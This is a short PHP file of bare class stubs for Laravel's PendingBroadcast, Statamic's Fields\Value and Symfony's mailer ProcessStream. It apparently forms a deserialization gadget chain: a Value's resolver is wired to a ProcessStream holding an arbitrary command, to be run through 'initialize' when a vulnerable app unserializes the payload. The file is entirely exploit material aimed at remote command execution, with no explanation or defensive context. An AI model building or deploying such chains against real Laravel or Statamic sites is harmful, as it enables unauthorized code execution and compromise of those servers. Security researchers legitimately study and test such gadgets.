<?php

namespace Illuminate\Broadcasting
{
    class PendingBroadcast
    {
        protected $events;

        public function __construct($events)
        {
            $this->events = $events;
        }
    }
}

namespace Statamic\Fields
{
    class Value
    {
        private $resolver;

        public function __construct($command)
        {
            $this->resolver = [
                new \Symfony\Component\Mailer\Transport\Smtp\Stream\ProcessStream($command),
                'initialize'
            ];
        }
    }
}

namespace Symfony\Component\Mailer\Transport\Smtp\Stream
{
    class ProcessStream
    {
        private $command;

        public function __construct($command)
        {
            $this->command = $command;
        }
    }
}
